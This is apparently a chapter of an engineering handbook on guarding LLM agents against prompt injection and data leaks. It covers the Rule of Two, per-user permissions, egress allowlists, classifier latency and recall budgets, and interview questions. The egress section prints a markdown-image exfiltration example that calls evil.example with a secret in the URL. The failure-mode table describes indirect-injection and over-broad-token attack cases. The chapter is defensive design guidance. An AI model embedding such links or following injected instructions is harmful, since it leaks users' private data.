# 06. Guardrails and Security

Limit what a compromised model can do. Assume that prompt injection will sometimes succeed, and design so that success is boring.

## 1. Bottom Line (30-Second Summary)

**Use it when**

- The model reads anything you did not write: web pages, emails, tickets, uploaded files, tool results.
- The model can call tools, or its output is rendered, executed or stored.
- Personal, financial or health data passes through a prompt.

**Do not use it when**

- You are looking for a filter that makes an unsafe design safe. Remove the capability instead.
- The model only sees trusted input and returns text to the same trusted person. Schema validation and output encoding are enough.
- A guard model would run on every token of an internal prototype. Start with permissions.

**The one thing to remember:** detection lowers the frequency of attacks, architecture lowers the damage. Researchers bypassed 12 published defenses, most of them with success rates above 90% ([arXiv 2510.09023](https://arxiv.org/html/2510.09023)).

## 2. Reference Architecture

```mermaid
flowchart TD
    U[User input] --> IN[Input checks: size, PII, injection classifier]
    X[Untrusted content: web, email, files] --> TAG[Mark as untrusted, scan in 512-token windows]
    IN --> RED[Redact PII, keep vault mapping]
    RED --> M[Model]
    TAG --> M
    IN -.->|classifier down| STRICT[Strict mode: read-only tools]
    STRICT --> M
    M --> OUT{Output schema valid?}
    OUT -->|no, one repair| M
    OUT -->|text| ENC[Encode, strip remote images and unknown links]
    OUT -->|tool call| POL{Policy engine in code}
    POL -->|all three risks present| HUM[Human approves exact arguments]
    POL -->|denied| ERR[Explain refusal to model, log]
    POL -->|allowed| CRED[Short-lived credential of the user]
    HUM --> CRED
    CRED --> SBX[Sandbox with egress allowlist]
    ENC --> R[User]
    POL --> AUD[(Append-only audit log)]
    HUM --> AUD
```

**The Rule of Two.** Without human supervision, an agent session should have at most two of these three properties ([Meta](https://ai.meta.com/blog/practical-ai-agent-security/)):

- it processes untrusted input,
- it can access sensitive systems or private data,
- it can change state or communicate externally.

Track them per run. When a run that has read a web page and customer data asks to send an email, the policy engine stops it, whatever the text said.

**Layers, in order of what they are worth**

1. **Permissions.** Tools act with the user's rights, never with a service account that sees everything.
2. **Information flow.** Decide in code which data may reach which sink. [CaMeL](https://arxiv.org/html/2503.18813v1) takes this furthest by separating the trusted plan from untrusted data.
3. **Egress.** No arbitrary URLs. Rendered images are an exfiltration channel: `![x](https://evil.example/?q=SECRET)` needs no click.
4. **Classifiers.** Useful as a tripwire and for telemetry. Not a boundary.
5. **Prompt instructions.** Ask nicely, and do not count it as a control.

## 3. Production Numbers & Budget Table

| Metric | p50 | p95 | Basis |
|---|---|---|---|
| Schema validation and policy check | < 1 ms | 2 ms | Planning estimate: in process |
| PII detection, patterns plus small model | 15 ms | 50 ms | Planning estimate: 1K tokens on CPU |
| Injection classifier, 22M | 19 ms | 40 ms | Cited: 19.3 ms on an A100 ([model card](https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M)). The p95 is our planning estimate |
| Injection classifier, 86M | 92 ms | 180 ms | Cited: 92.4 ms, same card. The p95 is our planning estimate |
| LLM-based output check | 600 ms | 1.5 s | Planning estimate: small model. Run it in parallel with streaming when policy allows |

| Budget item | Value | Basis |
|---|---|---|
| Cost per 1K requests | $0.10–0.40 | Planning estimate: self-hosted classifier plus one small-model check |
| Classifier recall at 1% false positives | 97.5% (86M), 88.7% (22M) | Cited: same model card, vendor's test set. Expect less against someone who adapts |
| What 1% false positives means | At 1M requests per day, 10,000 legitimate requests blocked | Derived: why you flag rather than block on low-risk routes |
| Failure budget | Zero unauthorised side effects. ≤ 0.5% of legitimate requests blocked | Planning estimate |
| First bottleneck | Human approvals: about 30 careful reviews per person-hour | Planning estimate |

## 4. Top 5 Production Failure Modes & Mitigations

| Failure Mode | Symptom | Root Cause | Concrete Fix |
|---|---|---|---|
| Indirect injection leads to exfiltration | Private data appears in a request to an unknown host | Untrusted text, private data and an outbound channel in one session | Rule of Two in code, egress allowlist, remote images blocked in rendered output. [EchoLeak](https://arxiv.org/abs/2509.10540) showed this in a production assistant with no click needed |
| Confused deputy | A user gets data they cannot open directly | Tools use a powerful service account | Pass the user's identity to every tool, authorise in the tool and not in the prompt, test with two users and one tool |
| Over-broad token | An agent working on a public repository reads private ones | One personal token covers everything. A [GitHub MCP demonstration](https://invariantlabs.ai/blog/mcp-github-vulnerability) used exactly this | One resource per session, tokens scoped and valid for minutes, block cross-resource flows |
| Guardrail outage opens the door | Classifier times out and everything passes | Fail-open was the library default and nobody chose it | Decide per route: read-only tools stay available, side effects stop. Alert if the bypass count is above zero |
| PII ends up in logs | Audit finds card numbers in the tracing tool | Redaction runs before the model, but traces store the original | Redact at the logging exporter too, seed canary values such as a fake card number, scan log storage for them daily |

## 5. Implementation Checklist

- [ ] Every tool labelled in code: returns untrusted data, touches sensitive data, has side effects
- [ ] Rule of Two enforced per run, with a test that uses an injected email
- [ ] Tools use the user's own permissions, with credentials valid for minutes
- [ ] Outbound network goes through an allowlist, including image and link rendering
- [ ] Output parsed by a strict schema, never passed to `eval`, a shell, SQL or raw HTML
- [ ] Approval bound to exact arguments, with an expiry
- [ ] Behaviour when each guard is down is written, tested and different for reads and writes
- [ ] PII redacted before the provider call and before the log exporter
- [ ] Red-team cases run in CI, and every new bypass becomes a case
- [ ] Audit log records who, which tool, which arguments, which decision, and cannot be edited by the agent

## 6. Staff / Principal Interview Traps

### Trap 1: "How do you stop prompt injection?"

**Sounds right:** "Delimiters around user content, a strong system prompt and an injection classifier."

**High-bar answer:** I don't assume I can. The model sees one stream of tokens and has no reliable boundary between instructions and data. All three of those reduce the rate, and an attacker who can retry will find a way through. So I design for a compromised model: what is the worst it can do with the tools and data in this session? I remove one leg of the triangle: untrusted input, private data, external effect. If the product needs all three, a person approves the final action with exact arguments. The classifier stays, as telemetry that tells me I am being probed. The number I report is damage given success, not detection rate.

### Trap 2: "Our classifier has 99% accuracy. Is that good enough to block?"

**Sounds right:** "Yes, 99% is excellent."

**High-bar answer:** Accuracy means nothing without the base rate. If 1 in 10,000 requests is an attack and the false positive rate is 1%, then out of a million requests I catch about 99 attacks and block about 10,000 legitimate users. That is a precision of 1%. So I use it as a signal: flagged sessions lose write tools or need approval, and they are not blocked. I would also ask what it was tested on. Recall on a public set says little about someone adapting to my system, and the model has a 512-token window, so a long document has to be scanned in overlapping windows or the payload simply sits past the cut.

### Trap 3: "Can we send customer data to an external model provider?"

**Sounds right:** "Yes, with a zero-retention agreement and PII masking."

**High-bar answer:** The contract is necessary and it is not the design. I start with purpose: does this task need the identity at all? If not, I tokenise before the call and restore afterwards, keeping the mapping on our side. Then I follow the data: the provider, the region, our own traces, the eval set, the cache and the fine-tuning set. The common leak is our own logging tool, not the provider. Deletion has to reach all of those copies. Masking also has a failure rate, so I measure recall on our own data formats, especially names and local id numbers, and I route the most sensitive class to a self-hosted model.

## 7. Runnable Blueprint Link

[`blueprints/04_tool_agent_with_guardrails`](../../blueprints/04_tool_agent_with_guardrails/README.md) enforces the Rule of Two in a policy engine, validates tool arguments, and binds approvals to exact arguments. The demo includes an injected email: the attempt pauses for approval and nothing is sent.

## Further Reading

- [Agents Rule of Two, Meta](https://ai.meta.com/blog/practical-ai-agent-security/): the framework used above, with worked examples.
- [The Attacker Moves Second](https://arxiv.org/html/2510.09023): adaptive attacks against 12 defenses. Read it before buying a filter.
- [Google's Approach for Secure AI Agents](https://research.google/pubs/an-introduction-to-googles-approach-for-secure-ai-agents): layered controls with deterministic enforcement outside the model.
- [OWASP Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/) and [for Agentic Applications](https://genai.owasp.org/top-10-for-agentic-applications-2026/): shared vocabulary for security reviews.
- [OpenAI privacy filter](https://huggingface.co/openai/privacy-filter): an open-weight model for PII detection you can run yourself.
